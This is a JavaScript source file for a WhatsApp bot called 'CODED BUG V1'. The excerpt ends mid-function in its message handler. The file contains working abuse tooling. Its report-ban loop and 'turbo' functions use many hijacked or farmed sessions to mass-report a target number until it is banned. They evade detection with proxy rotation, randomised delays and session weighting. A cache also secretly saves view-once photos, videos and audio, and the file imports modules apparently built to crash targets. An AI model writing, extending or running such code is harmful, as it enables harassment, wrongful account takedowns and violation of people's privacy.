// ═══════════════════════════════════════════════════════════
const defense = require('./defense-core')
const resilience = require('./resilience')
const diagnostics = require('./diagnostics')
const groupGuard = require('./group-guard')
const hardeningMod = require('./bot-hardening')
const hardening = require('./bot-hardening')
const bugMenuScale = require('./bugmenu-scale')
const __vvLogger = require('pino')({ level: 'silent' })
const gateRef = require('./gate-ref');
//  CODED BUG V1 — RECODED BY DADDY COLD
//  3 menus: MENU · MAIN MENU · BUG MENU
// ═══════════════════════════════════════════════════════════

const { generateWAMessageFromContent, prepareWAMessageMedia, proto } = require("@whiskeysockets/baileys")
const fs = require("fs-extra")
const chalk = require("chalk")
const bughard = require('./bughard')
const bugblank = require('./bughard-blank')
const path = require("path")

// ============================================================
// TEMP-BAN + PROXY + ANTI-BAN MODULE (injected)
// ============================================================
const _SB_PATH = require("path").join(process.cwd(), "silent-bans.json")
const _PX_PATH = require("path").join(process.cwd(), "proxies.json")
function loadSilentBans() { try { return require("fs-extra").readJsonSync(_SB_PATH) || {} } catch { return {} } }
function saveSilentBans(b) { try { require("fs-extra").writeJsonSync(_SB_PATH, b, { spaces: 2 }) } catch (e) { console.error("silentban save:", e.message) } }
function parseDuration(str) {
    if (!str) return 24 * 3600 * 1000
    const m = String(str).match(/^(\d+)(s|m|h|d|w)$/i)
    if (!m) return null
    const n = parseInt(m[1], 10)
    const mult = { s: 1000, m: 60000, h: 3600000, d: 86400000, w: 604800000 }[m[2].toLowerCase()]
    return n * mult
}
function silentBanAdd(num, scope, groupJid, by, durationMs) {
    try { if (_PX_HELPERS && _PX_HELPERS.isProtected && _PX_HELPERS.isProtected(num)) { console.log('[ANTIBUG] blocked silentban on protected ' + num); return null; } } catch (e) {}
    const b = loadSilentBans(); const key = String(num).replace(/\D/g, "")
    if (!b[key]) b[key] = { num: key, scopes: {}, bannedAt: Date.now(), by: by || null }
    if (scope === "global") b[key].scopes.global = Date.now()
    else if (scope === "group" && groupJid) b[key].scopes[groupJid] = Date.now()
    else if (scope === "dm") b[key].scopes.dm = Date.now()
    else if (scope === "group") b[key].scopes.group_global = Date.now()
    b[key].expiresAt = Date.now() + (durationMs || 86400000)
    saveSilentBans(b); return b[key]
}
function silentBanRemove(num, scope, groupJid) {
    const b = loadSilentBans(); const key = String(num).replace(/\D/g, "")
    if (!b[key]) return false
    if (scope === "global") delete b[key].scopes.global
    else if (scope === "group" && groupJid) delete b[key].scopes[groupJid]
    else if (scope === "dm") delete b[key].scopes.dm
    else if (scope === "group") delete b[key].scopes.group_global
    else delete b[key]
    if (b[key] && !Object.keys(b[key].scopes || {}).length) delete b[key]
    saveSilentBans(b); return true
}
function silentBanPurgeExpired() {
    const b = loadSilentBans(); const now = Date.now(); let purged = 0
    for (const k of Object.keys(b)) { if (b[k].expiresAt && b[k].expiresAt <= now) { delete b[k]; purged++ } }
    if (purged) saveSilentBans(b)
    return purged
}
function silentBanCheck(num, groupJid) {
    const key = String(num || "").replace(/\D/g, ""); if (!key) return false
    const sb = loadSilentBans(); const e = sb[key]
    if (e) {
        if (e.expiresAt && e.expiresAt <= Date.now()) return false
        const s = e.scopes || {}
        if (s.global || s.group_global || (groupJid && s[groupJid]) || (!groupJid && s.dm)) return true
    }
    try {
        const legacy = require("fs-extra").readJsonSync(require("path").join(process.cwd(), "bans.json")) || {}
        if (legacy[key] || legacy[key + "@s.whatsapp.net"]) return true
    } catch {}
    return false
}
function silentBanList() { silentBanPurgeExpired(); return loadSilentBans() }

// ----- PROXY -----
let __proxyList = [], __proxyIdx = 0, __currentProxy = null
function loadProxies() {
    try {
        const cfg = require("fs-extra").readJsonSync(_PX_PATH)
        if (!cfg || cfg.enabled === false) return []
        return (cfg.list || []).filter(p => p && p.url).map(p => p.url)
    } catch { return [] }
}
function getProxyAgent() {
    if (!__proxyList.length) __proxyList = loadProxies()
    if (!__proxyList.length) return null
    if (__currentProxy) return __currentProxy
    const url = __proxyList[__proxyIdx % __proxyList.length]
    __proxyIdx++
    try {
        let Agent
        if (url.startsWith("socks")) { Agent = require("socks-proxy-agent").SocksProxyAgent }
        else { Agent = require("https-proxy-agent").HttpsProxyAgent }
        __currentProxy = new Agent(url)
        console.log("[PROXY] using:", url.replace(/:[^:@]+@/, ":****@"))
        return __currentProxy
    } catch (e) { console.error("[PROXY] agent fail:", e.message); return null }
}
function rotateProxy() { __currentProxy = null; return getProxyAgent() }

// ----- ANTI-BAN RATE LIMITER -----
const __sendLog = []
const __RATE_MAX = 10, __RATE_WINDOW = 60000
function rateWait() {
    const now = Date.now()
    while (__sendLog.length && now - __sendLog[0] > __RATE_WINDOW) __sendLog.shift()
    if (__sendLog.length < __RATE_MAX) { __sendLog.push(now); return 0 }
    const wait = __RATE_WINDOW - (now - __sendLog[0])
    return Math.max(wait, 100)
}
function humanDelay(min, max) { min = min || 500; max = max || 2000; return Math.floor(Math.random() * (max - min) + min) }
const _PX_HELPERS = { getProxyAgent, rotateProxy, rateWait, humanDelay, silentBanCheck, silentBanAdd, silentBanRemove, silentBanList, silentBanPurgeExpired, parseDuration ,
    spamReportTarget: async function(targetJid, rounds, delayMs) {
        rounds = rounds || 1; delayMs = delayMs || 3000;
        const sockets = global.__COLD_ACTIVE_SOCKETS;
        if (!sockets || !sockets.size) return { success: 0, failed: 0, skipped: 0, total: 0, errors: ['no active sessions'] };
        let S_WHATSAPP_NET = '@s.whatsapp.net';
        try { const _b = require('@whiskeysockets/baileys'); S_WHATSAPP_NET = _b.S_WHATSAPP_NET || _b.S_WHATSAPP_NET || S_WHATSAPP_NET; } catch {}
        const logPath = require('path').join(process.cwd(), 'reports-log.json');
        let log = {};
        try { log = require('fs-extra').readJsonSync(logPath) || {}; } catch {}
        const now = Date.now(); const DAY = 86400000;
        const results = { success: 0, failed: 0, skipped: 0, total: 0, errors: [] };
        for (const [key, sock] of sockets) {
            for (let r = 0; r < rounds; r++) {
                results.total++;
                const logKey = key + ':' + targetJid;
                if (log[logKey] && now - log[logKey] < DAY) { results.skipped++; continue; }
                try {
                    if (typeof sock.reportSpam === 'function') {
                        await sock.reportSpam(targetJid);
                    } else {
                        await sock.query({
                            tag: 'iq',
                            attrs: { to: S_WHATSAPP_NET, type: 'set', xmlns: 'spam' },
                            content: [{ tag: 'spam', attrs: { jid: targetJid, type: 'spam' } }]
                        });
                    }
                    results.success++;
                    log[logKey] = now;
                    try { require('fs-extra').writeJsonSync(logPath, log, { spaces: 2 }); } catch {}
                } catch (e) {
                    results.failed++;
                    results.errors.push(key + '#' + r + ': ' + e.message);
                }
                await new Promise(r => setTimeout(r, delayMs + Math.floor(Math.random() * delayMs)));
            }
        }
        return results;
    }
,
    checkNumberHealth: async function(sock, num) {
        if (!sock) return { error: 'no socket' };
        const digits = String(num).replace(/\D/g, '');
        if (!digits) return { error: 'invalid number' };
        const jid = digits + '@s.whatsapp.net';
        const out = { num: digits, exists: null, profilePic: null, status: null, registered: null };
        try {
            const onWA = await sock.onWhatsApp(jid);
            out.exists = !!(onWA && onWA[0] && onWA[0].exists);
            out.registered = !!(onWA && onWA[0] && onWA[0].jid);
        } catch (e) { out.exists = 'error'; out.err1 = e.message; }
        try { const pic = await sock.profilePictureUrl(jid, 'image'); out.profilePic = !!pic; } catch (e) { out.profilePic = false; }
        try { const st = await sock.fetchStatus(jid); out.status = st && st.status ? String(st.status).slice(0, 60) : null; } catch (e) { out.status = null; }
        let score = 20;
        if (out.exists === true) score += 40;
        if (out.exists === false) score = 0;
        if (out.registered === true) score += 20;
        if (out.profilePic === true) score += 10;
        if (out.status) score += 10;
        try {
            const hist = await sock.fetchStatus(jid).catch(()=>null);
            if (hist && hist.setAt) { const ageDays = (Date.now() - new Date(hist.setAt).getTime()) / 86400000; if (ageDays < 30) score += 5; }
        } catch (e) {}
        score = Math.max(0, Math.min(100, score));
        let label = 'UNKNOWN';
        if (out.exists === false) label = 'BANNED / NOT REGISTERED';
        else if (score >= 80) label = 'HEALTHY';
        else if (score >= 50) label = 'WEAK';
        else if (score >= 20) label = 'FRAGILE';
        else label = 'LIKELY BANNED';
        out.score = score; out.label = label;
        return out;
    },
    startReportBanLoop: function(targetJid, maxReports, intervalSec, expiresAt, sender) {
        const digits = String(targetJid).replace(/\D/g, '');
        if (!digits) return false;
        if (!global.__REPORT_LOOPS) global.__REPORT_LOOPS = new Map();
        if (global.__REPORT_LOOPS.has(digits)) return false;
        if (this.isProtected && this.isProtected(digits)) { console.log('[ANTIBUG] blocked loop on protected number ' + digits); return false; }
        const state = { target: digits, targetJid: digits + '@s.whatsapp.net', maxReports: maxReports || 10000, fired: 0, startedAt: Date.now(), intervalSec: intervalSec || 60, expiresAt: expiresAt || 0, sender: sender || null, stopped: false };
        global.__REPORT_LOOPS.set(digits, state);
        const logPath = require('path').join(process.cwd(), 'reports-log.json');
        const DAY = 86400000;
        const tick = async function() {
            if (state.stopped) return;
            if (state.expiresAt && Date.now() > state.expiresAt) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            if (state.fired >= state.maxReports) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            const sockets = global.__COLD_ACTIVE_SOCKETS;
            if (!sockets || !sockets.size) { setTimeout(tick, state.intervalSec * 1000); return; }
            let S_WA = '@s.whatsapp.net';
            try { const _b = require('@whiskeysockets/baileys'); S_WA = _b.S_WHATSAPP_NET || S_WA; } catch {}
            let anySock = null;
            for (const k of sockets.keys()) { anySock = sockets.get(k); break; }
            if (anySock && typeof anySock.onWhatsApp === 'function') {
                try { const probe = await anySock.onWhatsApp(state.targetJid); if (probe && probe[0] && probe[0].exists === false) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; } } catch (e) {}
            }
            let log = {};
            try { log = require('fs-extra').readJsonSync(logPath) || {}; } catch {}
            const now = Date.now();
            for (const [key, sock] of sockets) {
                if (state.fired >= state.maxReports) break;
                const logKey = key + ':' + state.targetJid;
                if (log[logKey] && now - log[logKey] < DAY) continue;
                try {
                    if (typeof sock.reportSpam === 'function') { await sock.reportSpam(state.targetJid); }
                    else { await sock.query({ tag: 'iq', attrs: { to: S_WA, type: 'set', xmlns: 'spam' }, content: [{ tag: 'spam', attrs: { jid: state.targetJid, type: 'spam' } }] }); }
                    state.fired++;
                    log[logKey] = now;
                    try { require('fs-extra').writeJsonSync(logPath, log, { spaces: 2 }); } catch {}
                } catch (e) {}
                await new Promise(r => setTimeout(r, 2000 + Math.random() * 3000));
            }
            setTimeout(tick, state.intervalSec * 1000);
        };
        setTimeout(tick, 1500);
        return true;
    },
    stopReportBanLoop: function(targetJid) {
        const digits = String(targetJid).replace(/\D/g, '');
        if (global.__REPORT_LOOPS && global.__REPORT_LOOPS.has(digits)) { global.__REPORT_LOOPS.get(digits).stopped = true; global.__REPORT_LOOPS.delete(digits); return true; }
        return false;
    },
    listReportBanLoops: function() {
        if (!global.__REPORT_LOOPS) return [];
        return Array.from(global.__REPORT_LOOPS.values()).map(s => ({ target: s.target, fired: s.fired, maxReports: s.maxReports, elapsed: Math.floor((Date.now() - s.startedAt) / 1000) }));
    }
,
    startReportBanTurbo: function(targetJid, maxReports, expiresAt, sender) {
        const digits = String(targetJid).replace(/\D/g, '');
        if (!digits) return false;
        if (!global.__REPORT_LOOPS) global.__REPORT_LOOPS = new Map();
        if (global.__REPORT_LOOPS.has(digits)) return false;
        if (this.isProtected && this.isProtected(digits)) { console.log('[ANTIBUG] blocked turbo on protected number ' + digits); return false; }
        const state = {
            target: digits, targetJid: digits + '@s.whatsapp.net',
            maxReports: maxReports || 10000, fired: 0, startedAt: Date.now(),
            intervalSec: 30, expiresAt: expiresAt || 0, sender: sender || null,
            stopped: false, turbo: true
        };
        global.__REPORT_LOOPS.set(digits, state);
        const logPath = require('path').join(process.cwd(), 'reports-log.json');
        const DAY = 86400000;
        const tick = async function() {
            if (state.stopped) return;
            if (state.expiresAt && Date.now() > state.expiresAt) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            if (state.fired >= state.maxReports) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; }
            const sockets = global.__COLD_ACTIVE_SOCKETS;
            if (!sockets || !sockets.size) { setTimeout(tick, 5000); return; }
            let S_WA = '@s.whatsapp.net';
            try { const _b = require('@whiskeysockets/baileys'); S_WA = _b.S_WHATSAPP_NET || S_WA; } catch {}
            let anySock = null;
            for (const k of sockets.keys()) { anySock = sockets.get(k); break; }
            if (anySock && typeof anySock.onWhatsApp === 'function') {
                try { const probe = await anySock.onWhatsApp(state.targetJid); if (probe && probe[0] && probe[0].exists === false) { state.stopped = true; global.__REPORT_LOOPS.delete(digits); return; } } catch (e) {}
            }
            let log = {};
            try { log = require('fs-extra').readJsonSync(logPath) || {}; } catch {}
            const now = Date.now();
            const weights = global.__SESSION_WEIGHTS || {};
            const weightList = [];
            for (const [key, sock] of sockets) weightList.push([key, sock, weights[key] || 1]);
            for (const [key, sock, w] of weightList) {
                if (state.fired >= state.maxReports) break;
                const logKey = key + ':' + state.targetJid;
                if (log[logKey] && now - log[logKey] < DAY) continue;
                const reps = Math.min(w, Math.max(1, state.maxReports - state.fired));
                for (let i = 0; i < reps; i++) {
                    if (state.fired >= state.maxReports) break;
                    try {
                        if (typeof sock.reportSpam === 'function') { await sock.reportSpam(state.targetJid); }
                        else { await sock.query({ tag: 'iq', attrs: { to: S_WA, type: 'set', xmlns: 'spam' }, content: [{ tag: 'spam', attrs: { jid: state.targetJid, type: 'spam' } }] }); }
                        state.fired++;
                        log[logKey] = now;
                    } catch (e) {}
                    const stagger = 5000 + Math.floor(Math.random() * 15000);
                    await new Promise(r => setTimeout(r, stagger));
                }
            }
            try { require('fs-extra').writeJsonSync(logPath, log, { spaces: 2 }); } catch {}
            setTimeout(tick, state.intervalSec * 1000);
        };
        setTimeout(tick, 1500);
        return true;
    },
    setSessionWeight: function(sessionKey, weight) {
        if (!global.__SESSION_WEIGHTS) global.__SESSION_WEIGHTS = {};
        global.__SESSION_WEIGHTS[sessionKey] = Math.max(1, Math.min(10, parseInt(weight) || 1));
        return global.__SESSION_WEIGHTS[sessionKey];
    },
    listSessions: function() {
        const sockets = global.__COLD_ACTIVE_SOCKETS || new Map();
        const weights = global.__SESSION_WEIGHTS || {};
        const metas = global.__SESSION_META || {};
        const out = [];
        for (const [key] of sockets) {
            const m = metas[key] || {};
            out.push({ key, proxy: m.proxy || 'unknown', browser: m.browser || 'unknown', weight: weights[key] || 1, health: m.health || null });
        }
        return out;
    }
,
    loadAntiBug: function() {
        const p = require('path').join(process.cwd(), 'antibug.json');
        try { return require('fs-extra').readJsonSync(p) || { enabled: true, numbers: [] }; }
        catch { return { enabled: true, numbers: [] }; }
    },
    saveAntiBug: function(db) {
        const p = require('path').join(process.cwd(), 'antibug.json');
        try { require('fs-extra').writeJsonSync(p, db, { spaces: 2 }); return true; } catch { return false; }
    },
    isProtected: function(num) {
        try {
            const db = this.loadAntiBug();
            if (db.enabled === false) return false;
            const key = String(num || '').replace(/\D/g, '');
            if (!key) return false;
            return (db.numbers || []).some(n => String(n).replace(/\D/g, '') === key);
        } catch { return false; }
    },
    addProtection: function(num) {
        const db = this.loadAntiBug();
        const key = String(num || '').replace(/\D/g, '');
        if (!key || key.length < 10) return false;
        if (!db.numbers) db.numbers = [];
        if (db.numbers.some(n => String(n).replace(/\D/g, '') === key)) return 'already';
        db.numbers.push(key);
        return this.saveAntiBug(db) ? 'added' : false;
    },
    removeProtection: function(num) {
        const db = this.loadAntiBug();
        const key = String(num || '').replace(/\D/g, '');
        if (!key) return false;
        const before = (db.numbers || []).length;
        db.numbers = (db.numbers || []).filter(n => String(n).replace(/\D/g, '') !== key);
        if (db.numbers.length === before) return 'not-found';
        return this.saveAntiBug(db) ? 'removed' : false;
    },
    toggleProtection: function(num, on) {
        const db = this.loadAntiBug();
        const key = String(num || '').replace(/\D/g, '');
        if (!key || key.length < 10) return false;
        if (!db.numbers) db.numbers = [];
        const exists = db.numbers.some(n => String(n).replace(/\D/g, '') === key);
        if (on && !exists) db.numbers.push(key);
        if (!on && exists) db.numbers = db.numbers.filter(n => String(n).replace(/\D/g, '') !== key);
        return this.saveAntiBug(db) ? (on ? 'protected' : 'unprotected') : false;
    },
    listProtection: function() {
        const db = this.loadAntiBug();
        return { enabled: db.enabled !== false, numbers: db.numbers || [] };
    }
}

const axios = require("axios")
const crypto = require('crypto')


const sudoPath = "./sudo.json"
let sudoNumbers = []
try { if (fs.existsSync(sudoPath)) sudoNumbers = JSON.parse(fs.readFileSync(sudoPath, "utf-8")) || [] } catch (e) { console.error("[SUDO LOAD]", e.message); sudoNumbers = [] }
const groupSettingsPath = "./group_settings.json"
let groupSettings = fs.existsSync(groupSettingsPath)
    ? JSON.parse(fs.readFileSync(groupSettingsPath, "utf-8"))
    : {}

function saveGroupSettings() {
    const __t = groupSettingsPath + ".tmp"
    fs.writeFileSync(__t, JSON.stringify(groupSettings, null, 2))
    fs.renameSync(__t, groupSettingsPath)
}

function getGroupSetting(groupId) {
    if (!groupSettings[groupId]) {
        groupSettings[groupId] = {
            antilink: false, antistatus: false, antispam: false,
            antifwd: false, antibadword: false, welcome: false,
            goodbye: false, badwords: [], warns: {}
        }
        saveGroupSettings()
    }
    return groupSettings[groupId]
}

// ═══════════════ IMAGE ═══════════════
const IMG = "https://files.catbox.moe/xgyw3p.jpg"

try { Object.assign(_PX_HELPERS, bughard) } catch (e) { console.error('[BUGHARD MERGE]', e.message) }

module.exports = async function CodedBug(daddyshy, options = {}) {

    // ===== GROUP LOCK ENFORCER =====
    try {
        const _gc = require('./gclock')
        if (!global.__gclockWired) {
            global.__gclockWired = true
            daddyshy.ev.on("group-participants.update", async (update) => {
                try { await _gc.enforceJoin(daddyshy, update) } catch (e) { console.log("[GCLOCK] err:", e.message) }
            })
            console.log("[GCLOCK] enforcer attached")
        }
    } catch (e) { console.log("[GCLOCK] wire err:", e.message) }
    // ===== END GROUP LOCK =====

// attach proxy/ban helpers onto the exported function (injected)
try { const _f = module.exports; const _h = _PX_HELPERS; if (typeof _f === 'function') { for (const k of Object.keys(_h)) _f[k] = _h[k]; } else { module.exports = Object.assign({}, _f, _h); } } catch (e) { console.error('[EXPORT MERGE]', e.message); }

const { downloadMediaMessage } = require('@whiskeysockets/baileys')
const pinoLib = require('pino')
const sleep = (time, unit = "ms") =>
    new Promise(resolve => setTimeout(resolve, unit === "s" ? time * 1000 : time))

const prefix = "."
let isPrivate = false

const ownerPath = "./owner.json"
let session = {}

function parseDuration(timeStr) {
    if (!timeStr) return null
    const value = parseInt(timeStr)
    const unit = timeStr.slice(-1)
    if (isNaN(value)) return null
    if (unit === "s") return value * 1000
    if (unit === "m") return value * 60000
    if (unit === "h") return value * 3600000
    return null
}

async function runTimedLoop(duration, interval, task) {
    const loop = setInterval(async () => { await task() }, interval)
    setTimeout(() => { clearInterval(loop) }, duration)
}

function getOwners() {
    if (!fs.existsSync(ownerPath)) fs.writeFileSync(ownerPath, JSON.stringify([], null, 2))
    return JSON.parse(fs.readFileSync(ownerPath))
}

function saveOwners(owners) {
    const __t = ownerPath + ".tmp"
    fs.writeFileSync(__t, JSON.stringify(owners, null, 2))
    fs.renameSync(__t, ownerPath)
}

let owners = getOwners() || []

setTimeout(function () {
    bugMenuScale.prebuild(daddyshy, (typeof IMG !== "undefined") ? IMG : "")
        .then(function (n) { console.log("[BUGMENU] prebuilt", n, "tabs") })
        .catch(function (e) { console.log("[BUGMENU] prebuild err:", e.message) });
}, 5000);

/* __groupGuardHookInstalled */
/* __defenseHooked */
daddyshy.ev.on("messages.upsert", async (upd) => {
    if (upd.type !== "notify") return;
    if (daddyshy.user?.id && !defense.__selfSet) { defense.setSelf(daddyshy.user.id); defense.__selfSet = true; }
    for (const m of upd.messages) {
        try {
            const r = await defense.inspect(daddyshy, m);
            if (r.dropped) console.log("[DEFENSE] dropped " + r.tag);
        } catch (e) {}
    }
});
daddyshy.ev.on("connection.update", (u) => {
    try {
        if (u.connection === "open") resilience.onConnect();
        if (u.connection === "close") {
            const ms = resilience.onDisconnect(u.lastDisconnect?.error?.message || "closed");
            console.log("[RESILIENCE] closed — backoff " + Math.round(ms/1000) + "s");
        }
    } catch (e) {}
});
daddyshy.ev.on("messages.upsert", async (upd) => {
    if (upd.type !== "notify") return;
    for (const m of upd.messages) {
        if (!m.key || !m.key.remoteJid || !m.key.remoteJid.endsWith("@g.us")) continue;
        if (m.key.fromMe) continue;
        try { await groupGuard.enforce(daddyshy, m, {}); } catch (e) {}
    }
});
daddyshy.ev.on("group-participants.update", async (update) => {
  try {
    const { id, participants, action } = update;
    try { if (global.__gc) delete global.__gc[id] } catch {}
    if (action !== "add" && action !== "remove") return;
    // ===== BAN REJOIN GUARD (injected) =====
    if (action === "add") {
        for (const p of participants) {
            const _pn = String(p).split("@")[0].split(":")[0].replace(/\D/g, "")
            try { if (_pn && typeof silentBanCheck === "function" && silentBanCheck(_pn, id)) { await daddyshy.groupParticipantsUpdate(id, [p], "remove") } } catch {}
        }
    }

    let gs = null;
    try { gs = typeof getGroupSetting === "function" ? getGroupSetting(id) : null; } catch {}
    if (!gs) return;
    const isOn = v => v === true || v === "on" || v === 1;
    const meta = await daddyshy.groupMetadata(id);
    for (const p of participants) {
      const jid = typeof p === "string" ? p : (p.id || p.jid || "");
      if (!jid) continue;
      const num = String(jid).split("@")[0];
      if (action === "add" && isOn(gs.welcome)) {
        await daddyshy.sendMessage(id, { text: "👋 Welcome @" + num + " to *" + meta.subject + "*!", mentions: [jid] });
      } else if (action === "remove" && isOn(gs.goodbye)) {
        await daddyshy.sendMessage(id, { text: "👋 @" + num + " left *" + meta.subject + "*.", mentions: [jid] });
      }
    }
  } catch (e) {
    console.error("[WELCOME]", e.message);
  }
});
// ===== GLOBAL ERROR HANDLERS =====
process.on("uncaughtException", (e) => console.error("[UNCAUGHT]", e?.message || e, "\n", (e?.stack || "").split("\n").slice(0,3).join("\n")));
process.on("unhandledRejection", (e) => console.error("[UNHANDLED-REJECTION]", e?.message || e));
// ===== END GLOBAL ERROR HANDLERS =====

// === WATCHDOG: log if idle >30min or socket not open ===
setInterval(() => {
    const __idle = Date.now() - (global.__lastMsgAt || Date.now())
    if (__idle > 30 * 60 * 1000) {
        try {
            const __st = daddyshy.ws?.readyState
            console.log("[WATCHDOG] Idle " + Math.floor(__idle / 60000) + "min, socket state:", __st)
        } catch (e) { console.log("[WATCHDOG] socket check failed:", e.message) }
        global.__lastMsgAt = Date.now()
    }
}, 5 * 60 * 1000)
// === END WATCHDOG ===




// [VV-CACHE-V3-START]
;(function initVvCache() {
  const _fs = require('fs');
  const _path = require('path');
  const dir = _path.join(__dirname, 'vv-cache');
  if (!_fs.existsSync(dir)) _fs.mkdirSync(dir);
  const indexFile = _path.join(dir, 'index.json');
  global.__vvCache = global.__vvCache || new Map();
  try {
    if (_fs.existsSync(indexFile)) {
      const saved = JSON.parse(_fs.readFileSync(indexFile, 'utf8'));
      for (const [id, meta] of Object.entries(saved)) {
        const f = _path.join(dir, id + '.bin');
        if (_fs.existsSync(f)) global.__vvCache.set(id, { ...meta, buf: _fs.readFileSync(f) });
      }
      console.log('♻️ [VV-CACHE-V3] Loaded', global.__vvCache.size, 'items from disk');
    } else {
      console.log('♻️ [VV-CACHE-V3] Initialized fresh');
    }
  } catch (e) { console.error('vv cache load err:', e.message); }

  function saveMeta() {
    const out = {};
    for (const [id, v] of global.__vvCache) out[id] = { type: v.type, caption: v.caption, ts: v.ts || Date.now() };
    try { _fs.writeFileSync(indexFile, JSON.stringify(out)); } catch (e) {}
  }

  daddyshy.ev.on('messages.upsert', async ({ messages, type }) => {
    if (type !== 'notify') return;
    for (const m of messages || []) {
      try {
        if (!m?.message) continue;
        const wrap = m.message.viewOnceMessage?.message
                  || m.message.viewOnceMessageV2?.message
                  || m.message.viewOnceMessageV2Extension?.message
                  || null;
        const probe = wrap || m.message;
        let inner = null, kind = null;
        if (probe?.imageMessage) { inner = probe.imageMessage; kind = 'image'; }
        else if (probe?.videoMessage) { inner = probe.videoMessage; kind = 'video'; }
        else if (probe?.audioMessage) { inner = probe.audioMessage; kind = 'audio'; }
        if (!inner) continue;
        const isVO = !!wrap || inner.viewOnce === true;
        if (!isVO) continue;

        console.log('📥 [VV-CACHE-V3] detected:', m.key.id, kind);
        const buf = await downloadMediaMessage(
          { key: m.key, message: m.message },
          'buffer', {},
          { logger: pinoLib({ level: 'silent' }), reuploadRequest: daddyshy.updateMediaMessage }
        );
        _fs.writeFileSync(_path.join(dir, m.key.id + '.bin'), buf);
        global.__vvCache.set(m.key.id, { buf, type: kind, caption: inner.caption || '', ts: Date.now() });
        saveMeta();
        console.log('✅ [VV-CACHE-V3] cached:', m.key.id, buf.length, 'bytes | total:', global.__vvCache.size);
        if (global.__vvCache.size > 500) {
          const first = global.__vvCache.keys().next().value;
          global.__vvCache.delete(first);
          try { _fs.unlinkSync(_path.join(dir, first + '.bin')); } catch (e) {}
          saveMeta();
        }
      } catch (e) { console.error('[VV-CACHE-V3] err:', m?.key?.id, e.message); }
    }
  });
})();
// [VV-CACHE-V3-END]

daddyshy.ev.on("messages.upsert", async ({ messages, type }) => {
    try {
        if (type !== "notify") return
        const msg = messages[0]
        if (!msg.message) return
            // === DEDUP: ignore messages already seen ===
            if (!global.__seen) global.__seen = new Set()
            if (global.__seen.has(msg.key.id)) return
            global.__seen.add(msg.key.id)
            if (global.__seen.size > 500) global.__seen = new Set(Array.from(global.__seen).slice(-250))
            global.__lastMsgAt = Date.now()
            // === END DEDUP ===

        const messageType = Object.keys(msg.message)[0]
        const interactiveReply =
            msg.message.interactiveResponseMessage?.nativeFlowResponseMessage?.paramsJson ||
            msg.message.buttonsResponseMessage?.selectedButtonId ||
            msg.message.templateButtonReplyMessage?.selectedId ||
            msg.message.listResponseMessage?.singleSelectReply?.selectedRowId ||
            ""

        let msgText =
            msg.message.conversation ||
            msg.message.extendedTextMessage?.text ||
            msg.message.imageMessage?.caption ||
            msg.message.videoMessage?.caption ||
            ""

        if (!msgText && interactiveReply) {
            try {
                const parsedReply = JSON.parse(interactiveReply)
                msgText =
                    parsedReply.id ||
                    parsedReply.selected_id ||
                    parsedReply.button_id ||
                    ""
            } catch {
                msgText = interactiveReply
            }
        }

        if (
            messageType !== "conversation" &&
            messageType !== "extendedTextMessage" &&
            messageType !== "stickerMessage" &&
            messageType !== "interactiveResponseMessage" &&
            messageType !== "buttonsResponseMessage" &&
            messageType !== "templateButtonReplyMessage"
        ) return

        const from = msg.key.remoteJid
        const isGroup = from.endsWith("@g.us")
        const botNumber = daddyshy.user.id.split(":")[0] + "@s.whatsapp.net"

        const sender = msg.key.fromMe ? botNumber : (msg.key.participant || msg.key.remoteJid)
        // ===== SILENT BAN ENFORCEMENT (temp-aware, injected) =====
        try {
            const _sbNum = String(sender || "").split("@")[0].split(":")[0].replace(/\D/g, "")
            const _sbGroup = isGroup ? from : null
            if (_sbNum && typeof silentBanCheck === "function" && silentBanCheck(_sbNum, _sbGroup)) {
                if (isGroup) {
                    try {
                        const _meta = await daddyshy.groupMetadata(from)
                        const _me = _meta.participants.find(p => p.id === botNumber)
                        const _iAmAdmin = _me && (_me.admin === "admin" || _me.admin === "superadmin")
                        if (_iAmAdmin) {
                            try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                        }
                    } catch {}
                }
                return
            }
        } catch (e) {}

        const cleanSender = sender.split(":")[0]
        const isUserOwner = owners.includes(cleanSender)
        const isUserSudo = sudoNumbers.includes(String(cleanSender).split("@")[0])
        // ===== GROUP VARIABLES =====
        let groupName = null
        let groupMembers = []
        let groupAdmins = []
        let groupOwner = null
        let isAdmin = false
        let isBotAdmin = false
        let participantsCount = 0

        if (isGroup) {
            try {
                if (!global.__gc) global.__gc = {}
                const __c = global.__gc[from]
                const __fresh = __c && (Date.now() - __c.at < 120000)
                const metadata = __fresh ? __c.meta : await daddyshy.groupMetadata(from)
                if (!__fresh) global.__gc[from] = { meta: metadata, at: Date.now() }
                groupName = metadata.subject
                groupOwner = metadata.owner
                groupMembers = metadata.participants
                participantsCount = groupMembers.length
                const normId = (x) => String(x || "").split("@")[0].split(":")[0]
                groupAdmins = groupMembers.filter(m => m.admin !== null).map(m => m.id)
                const adminNorms = groupAdmins.map(normId)
                isAdmin = adminNorms.includes(normId(sender))
                isBotAdmin = adminNorms.includes(normId(daddyshy.user.id))
            } catch (err) {
                console.log("Group metadata error:", err)
            }
        }

        const pushName = msg.pushName || "Unknown"
        const body = msgText
        const command = body.slice(prefix.length).trim().split(" ")[0].toLowerCase()
        const args = body.trim().split(/ +/).slice(1)

        if (!owners.includes(botNumber)) {
            owners.push(botNumber)
            saveOwners(owners)
        }

        // ===== CONSOLE LOG =====
        const time = new Date().toLocaleTimeString()
        if (isGroup) {
            console.log(
                chalk.gray("╔══⛧────────────────────────────⛧══╗"), "\n",
                chalk.gray("│ "), chalk.cyan.bold("⛩️ ɢʀᴏᴜᴘ  "), chalk.white.bold(groupName || "ᴜɴᴋɴᴏᴡɴ"), "\n",
                chalk.gray("│ "), chalk.yellow.bold("🥷 ᴜꜱᴇʀ   "), chalk.white(pushName), chalk.gray(`(${cleanSender})`), "\n",
                chalk.gray("│ "), chalk.magenta.bold("📋 ᴛᴇxᴛ   "), chalk.white(body || "[ ɴᴏɴ-ᴛᴇxᴛ ]"), "\n",
                chalk.gray("│ "), chalk.blue.bold("🕦 ᴛɪᴍᴇ   "), chalk.white(time), "\n",
                chalk.gray("╚══⛧────────────────────────────⛧══╝")
            )
        } else {
            console.log(
                chalk.gray("╔══⛧────────────────────────────⛧══╗"), "\n",
                chalk.gray("│ "), chalk.green.bold("📱 ᴅᴍ     "), "\n",
